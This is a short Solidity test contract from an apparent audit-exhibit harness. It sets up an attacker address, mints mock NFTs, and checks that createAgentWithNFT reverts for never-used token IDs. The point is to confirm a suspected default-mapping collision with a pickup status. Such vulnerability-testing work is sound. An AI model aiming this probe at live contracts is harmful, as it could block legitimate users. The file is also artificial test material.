// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "./MockERC721.sol";

contract Exploit_434_L07_r1 is ExhibitHarness {
    MockERC721 nft;

    function _tryCreate(address bob, bytes32 pid, uint256 tokenId) private returns (bool ok) {
        vm.prank(bob);
        (ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid, "base64Proposal", address(0), "https://server", tokenId
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address bob = address(0xB0B);
        _attacker(bob);

        nft.mint(bob, 0);
        nft.mint(bob, type(uint256).max);

        bool ok0 = _tryCreate(bob, keccak256("fresh-project-0"), 0);
        bool okMax = _tryCreate(bob, keccak256("fresh-project-max"), type(uint256).max);

        // Hypothesis: default mapping value collides with Status.Pickup, so even
        // never-used tokenIds revert. If either call succeeds, the hypothesis is
        // disproven and the test must fail.
        assertFalse(ok0, "fresh tokenId 0 was usable; default-value collision disproven");
        assertFalse(okMax, "fresh tokenId max was usable; default-value collision disproven");
    }
}
